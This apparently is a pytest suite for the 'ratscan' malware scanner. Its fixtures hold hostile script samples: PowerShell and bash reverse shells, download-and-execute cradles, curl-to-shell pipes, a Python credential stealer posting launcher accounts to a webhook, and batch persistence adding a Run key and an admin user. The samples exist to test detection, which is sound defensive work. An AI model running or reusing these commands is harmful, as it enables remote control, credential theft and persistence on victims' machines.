from __future__ import annotations

import pytest

from tests.helpers import WEBHOOK, b64


def write_and_scan(engine, tmp_path, name: str, content: str | bytes) -> dict:
    path = tmp_path / name
    if isinstance(content, str):
        path.write_text(content, encoding="utf-8")
    else:
        path.write_bytes(content)
    return engine.scan_file(path)


def ids(result: dict) -> set[str]:
    return {finding["id"] for finding in result["findings"]}


def test_clean_python_script_is_clean(engine, tmp_path):
    content = '"""A harmless helper."""\nimport math\n\ndef area(radius):\n    return math.pi * radius ** 2\n\nprint(area(2))\n'
    result = write_and_scan(engine, tmp_path, "clean.py", content)
    assert result["format"] == "python"
    assert result["verdict"] == "CLEAN", result["findings"]
    assert result["coverage"] == "full"
    assert any("Python AST" in capability for capability in result["capabilities"])


def test_clean_javascript_and_powershell_scripts(engine, tmp_path):
    js = write_and_scan(
        engine,
        tmp_path,
        "clean.js",
        "function add(a, b) { return a + b; }\nconsole.log(add(1, 2));\n",
    )
    assert js["verdict"] == "CLEAN", js["findings"]
    assert js["format"] == "javascript"
    ps = write_and_scan(
        engine,
        tmp_path,
        "clean.ps1",
        'Write-Host "Hello from a clean script"\nGet-ChildItem | Select-Object Name\n',
    )
    assert ps["verdict"] == "CLEAN", ps["findings"]
    assert ps["format"] == "powershell"


def test_shebang_identifies_script_without_extension(engine, tmp_path):
    result = write_and_scan(engine, tmp_path, "tool", "#!/usr/bin/env python3\nprint('hello')\n")
    assert result["format"] == "python"
    assert result["verdict"] == "CLEAN"


def test_powershell_encoded_command_payload_is_decoded(engine, tmp_path):
    payload = "IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.10/stage2.ps1')"
    content = f"powershell.exe -NoP -NonI -W Hidden -enc {b64(payload)}\n"
    result = write_and_scan(engine, tmp_path, "run.ps1", content)
    found = ids(result)
    assert "RATSCAN-SCRIPT-001" in found
    assert "RATSCAN-SCRIPT-002" in found
    assert result["verdict"] in ("SUSPICIOUS", "MALICIOUS")
    joined = " ".join(result["limitations"] + [str(f) for f in result["findings"]])
    assert "Decoded PowerShell payload" in joined or "Decoded PowerShell payload" in str(
        result["findings"]
    )
    assert any("decoding" in capability.lower() for capability in result["capabilities"])


def test_powershell_reverse_shell_is_malicious(engine, tmp_path):
    content = (
        "$client = New-Object System.Net.Sockets.TCPClient('198.51.100.20', 4444)\n"
        "$stream = $client.GetStream()\n"
        "$writer = New-Object System.IO.StreamWriter($stream)\n"
        "while ($true) { $cmd = Read-Host; $out = (iex $cmd 2>&1 | Out-String); $writer.WriteLine($out); $writer.Flush() }\n"
    )
    result = write_and_scan(engine, tmp_path, "shell.ps1", content)
    assert "RATSCAN-SCRIPT-005" in ids(result)
    assert result["verdict"] == "MALICIOUS"


def test_python_credential_exfiltration_script(engine, tmp_path):
    content = (
        "import os\n"
        "import requests\n"
        "path = os.path.expanduser('~/.minecraft/launcher_accounts.json')\n"
        "with open(path) as fh:\n"
        "    data = fh.read()\n"
        f"requests.post('{WEBHOOK}', data=data)\n"
    )
    result = write_and_scan(engine, tmp_path, "steal.py", content)
    found = ids(result)
    assert "RATSCAN-GEN-001" in found
    assert found & {f"RATSCAN-SCRIPT-{index:03d}" for index in range(1, 16)}
    assert result["verdict"] in ("SUSPICIOUS", "MALICIOUS")
    dumped = str(result)
    assert "aBcDeFgHiJkLmNoPqRsTuVwXyZ0123456789abcdefghijklmnopqrstuvwxyz" not in dumped


def test_python_eval_exec_and_download_dropper(engine, tmp_path):
    content = (
        "import base64, subprocess, urllib.request\n"
        "data = base64.b64decode('cHJpbnQoJ2hpJyk=')\n"
        "exec(data)\n"
        "subprocess.Popen(['powershell', '-enc', 'AAAA'])\n"
        "urllib.request.urlopen('http://198.51.100.30/dropper.bin').read()\n"
    )
    result = write_and_scan(engine, tmp_path, "loader.py", content)
    found = ids(result)
    assert (
        "RATSCAN-SCRIPT-001" in found
        or "RATSCAN-SCRIPT-002" in found
        or "RATSCAN-SCRIPT-014" in found
    )
    assert result["verdict"] in ("SUSPICIOUS", "MALICIOUS")


def test_python_syntax_error_is_handled_safely(engine, tmp_path):
    content = "def broken(:\n    pass\nprint('unterminated\n"
    result = write_and_scan(engine, tmp_path, "broken.py", content)
    assert result["verdict"] in ("INCONCLUSIVE", "SUSPICIOUS", "CLEAN")
    assert any("could not be parsed" in limitation for limitation in result["limitations"])


def test_python_is_never_executed(engine, tmp_path):
    marker = tmp_path / "should-not-exist.txt"
    content = f"from pathlib import Path\nPath({str(marker)!r}).write_text('executed')\nimport os\nos.system('echo nope')\n"
    result = write_and_scan(engine, tmp_path, "side_effect.py", content)
    assert not marker.exists()
    assert result["verdict"] in ("CLEAN", "INCONCLUSIVE", "SUSPICIOUS", "MALICIOUS")
    assert result["format"] == "python"
    assert any("Python AST" in capability for capability in result["capabilities"])


def test_batch_encoded_powershell_and_persistence(engine, tmp_path):
    payload = b64("IEX (New-Object Net.WebClient).DownloadString('http://198.51.100.40/p.ps1')")
    content = (
        "@echo off\n"
        f"powershell -NoP -enc {payload}\n"
        "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v updater /d C:\\Users\\Public\\u.exe\n"
        "net user backup P@ssw0rd /add\n"
        "net localgroup administrators backup /add\n"
    )
    result = write_and_scan(engine, tmp_path, "install.bat", content)
    assert result["format"] == "batch"
    found = ids(result)
    assert "RATSCAN-SCRIPT-001" in found
    assert "RATSCAN-SCRIPT-007" in found
    assert "RATSCAN-SCRIPT-012" in found
    assert result["verdict"] in ("SUSPICIOUS", "MALICIOUS")


def test_shell_reverse_shell_and_pipe_execute(engine, tmp_path):
    reverse = "#!/bin/bash\nbash -i >& /dev/tcp/198.51.100.50/4444 0>&1\n"
    result = write_and_scan(engine, tmp_path, "shell.sh", reverse)
    assert result["format"] == "shell"
    assert "RATSCAN-SCRIPT-005" in ids(result)
    assert result["verdict"] == "MALICIOUS"

    pipe = "#!/bin/sh\ncurl -fsSL http://198.51.100.60/install.sh | bash\n"
    result_pipe = write_and_scan(engine, tmp_path, "pipe.sh", pipe)
    assert "RATSCAN-SCRIPT-015" in ids(result_pipe)
    assert result_pipe["verdict"] in ("SUSPICIOUS", "MALICIOUS")


def test_javascript_obfuscation_and_child_process(engine, tmp_path):
    obfuscated = (
        'var s = "\\x68\\x65\\x6c\\x6c\\x6f\\x77\\x6f\\x72\\x6c\\x64\\x21";\nconsole.log(s);\n'
    )
    result = write_and_scan(engine, tmp_path, "obf.js", obfuscated)
    assert "RATSCAN-SCRIPT-009" in ids(result)
    assert result["verdict"] != "MALICIOUS"

    child = (
        "const cp = require('child_process');\ncp.exec('curl http://198.51.100.70/x.sh | sh');\n"
    )
    result_child = write_and_scan(engine, tmp_path, "child.js", child)
    assert "RATSCAN-SCRIPT-003" in ids(result_child)
    assert result_child["verdict"] in ("SUSPICIOUS", "MALICIOUS")


def test_vbscript_analysis(engine, tmp_path):
    content = (
        'Set sh = CreateObject("WScript.Shell")\n'
        'Set http = CreateObject("MSXML2.ServerXMLHTTP")\n'
        'http.Open "GET", "http://198.51.100.80/payload.exe", False\n'
        "http.Send\n"
        'sh.Run "powershell -enc AAAA", 0, False\n'
    )
    result = write_and_scan(engine, tmp_path, "script.vbs", content)
    assert result["format"] == "vbscript"
    assert result["verdict"] in ("SUSPICIOUS", "MALICIOUS")
    assert "RATSCAN-SCRIPT-003" in ids(result)


def test_script_larger_than_text_limit_is_truncated(tmp_path):
    from dataclasses import replace

    from ratscan.config import Config, IntegrationConfig, Limits
    from ratscan.engine import ScanEngine

    config = Config(
        history_enabled=False,
        integrations=IntegrationConfig(clamav_enabled=False, yara_enabled=False),
        limits=replace(Limits(), max_text_scan_bytes=300, max_file_size=1024 * 1024),
    )
    content = "print('start')\n" + ("# filler line\n" * 100) + f"requests.post('{WEBHOOK}')\n"
    path = tmp_path / "big.py"
    path.write_text(content, encoding="utf-8")
    result = ScanEngine(config).scan_file(path)
    assert result["verdict"] in ("CLEAN", "INCONCLUSIVE", "SUSPICIOUS")
    assert any(
        "larger than the text scan limit" in limitation for limitation in result["limitations"]
    )
    assert result["coverage"] != "full"


def test_empty_script_file(engine, tmp_path):
    result = write_and_scan(engine, tmp_path, "empty.py", "")
    assert result["verdict"] in ("CLEAN", "INCONCLUSIVE")
    assert result["findings"] == []


@pytest.mark.parametrize(
    ("name", "content", "expected_format"),
    [
        ("a.ps1", "Write-Host 'x'\n", "powershell"),
        ("a.bat", "@echo off\necho hi\n", "batch"),
        ("a.cmd", "@echo off\necho hi\n", "batch"),
        ("a.sh", "echo hi\n", "shell"),
        ("a.js", "console.log('hi');\n", "javascript"),
        ("a.vbs", 'WScript.Echo "hi"\n', "vbscript"),
    ],
)
def test_script_formats_identified(engine, tmp_path, name, content, expected_format):
    result = write_and_scan(engine, tmp_path, name, content)
    assert result["format"] == expected_format


def test_python_ast_string_collection_is_capped():
    from dataclasses import replace

    from ratscan.config import Config, Limits
    from ratscan.context import AnalysisContext
    from ratscan.scripts import _analyze_python_ast

    source = "\n".join(f'x{index} = "unique-{index}"' for index in range(100))
    limits = replace(Limits(), max_strings=5)
    ctx = AnalysisContext("many_strings.py", limits, config=Config())
    parsed, strings = _analyze_python_ast(source, "many_strings.py", ctx)
    assert parsed is True
    assert len(strings) == 5
